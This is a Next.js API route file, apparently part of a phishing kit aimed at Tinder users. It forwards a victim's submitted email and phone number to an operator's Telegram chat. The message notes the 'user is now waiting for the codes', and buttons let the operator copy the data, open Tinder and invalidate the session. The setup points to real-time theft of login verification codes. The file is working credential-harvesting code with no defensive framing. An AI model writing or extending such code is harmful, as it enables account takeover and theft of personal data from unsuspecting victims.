import { NextRequest, NextResponse } from 'next/server';
import { sendMessage } from '@/lib/telegram';

export async function POST(request: NextRequest) {
  try {
    const { sessionId, email, phone } = await request.json();

    if (!sessionId || !email || !phone) {
      return NextResponse.json(
        { success: false, error: 'Missing required fields' },
        { status: 400 }
      );
    }

    const chatId = process.env.TELEGRAM_CHAT_ID;

    if (!chatId) {
      console.warn('⚠️  TELEGRAM_CHAT_ID not set');
      return NextResponse.json(
        { success: false, error: 'Telegram not configured' },
        { status: 500 }
      );
    }

    // Send contact information to Telegram bot
    const message = `
<b> CONTACT INFORMATION SUBMITTED</b>

<b> Email:</b> <code>${email}</code>
<b> Phone:</b> <code>${phone}</code>

<b>Time:</b> ${new Date().toLocaleString()}

<i>⚠️ User is now waiting for the codes...</i>
`.trim();

    const keyboard = {
      inline_keyboard: [
        [
          { text: '📋 Copy Email', callback_data: `copy_email_${sessionId}` },
          { text: '📋 Copy Phone', callback_data: `copy_phone_${sessionId}` }
        ],
        [
          { text: '🔗 Open Tinder', url: 'https://tinder.com' }
        ],
        [
          { text: '🚫 Invalidate Session', callback_data: `invalidate_${sessionId}` }
        ]
      ]
    };

    const sent = await sendMessage(chatId, message, {
      parse_mode: 'HTML',
      reply_markup: keyboard,
    });

    if (!sent) {
      return NextResponse.json(
        { success: false, error: 'Failed to send to Telegram' },
        { status: 500 }
      );
    }

    return NextResponse.json({ success: true });
  } catch (error) {
    console.error('Error submitting contact info:', error);
    return NextResponse.json(
      { success: false, error: 'Internal server error' },
      { status: 500 }
    );
  }
}
